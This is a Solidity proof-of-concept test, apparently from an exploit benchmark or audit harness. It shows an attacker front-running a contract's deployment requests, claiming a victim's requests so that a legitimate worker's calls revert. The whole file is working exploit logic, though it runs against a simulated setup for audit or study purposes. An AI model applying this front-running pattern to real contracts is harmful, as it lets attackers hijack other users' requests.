// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L11_r1 is ExhibitHarness {
    function _setupRequests(address user, uint256 n) internal returns (bytes32[] memory ids) {
        ids = new bytes32[](n);
        vm.startPrank(user);
        for (uint256 i = 0; i < n; i++) {
            bytes32 pid = keccak256(abi.encode("proj", i));
            ids[i] = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server.example.com");
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = makeAddr("victim");
        address worker = makeAddr("worker");
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(victim);

        // Victim creates 5 issued deployment requests
        bytes32[] memory ids = _setupRequests(victim, 5);

        // Probe: a legitimate worker can pick up a fresh request before attack
        vm.prank(worker);
        (bool okB,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, ids[0], ids[0])
        );
        assertTrue(okB, "probe before failed");

        // Attacker front-runs and picks up the remaining requests
        vm.startPrank(attacker);
        for (uint256 i = 1; i < ids.length; i++) {
            blueprint.submitDeploymentRequest(ids[i], ids[i]);
        }
        vm.stopPrank();

        // Fresh legitimate worker operation on a fresh request now reverts (all requests stolen)
        // create a fresh request from victim and have attacker grab it, then worker tries
        bytes32 freshPid = keccak256("fresh");
        vm.prank(victim);
        bytes32 freshId = blueprint.createProjectIDAndDeploymentRequest(freshPid, "proposal", "https://server.example.com");
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(freshId, freshId);

        vm.prank(worker);
        (bool okA,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, freshId, freshId)
        );
        assertFalse(okA, "worker still able to pick up after attack");
    }
}
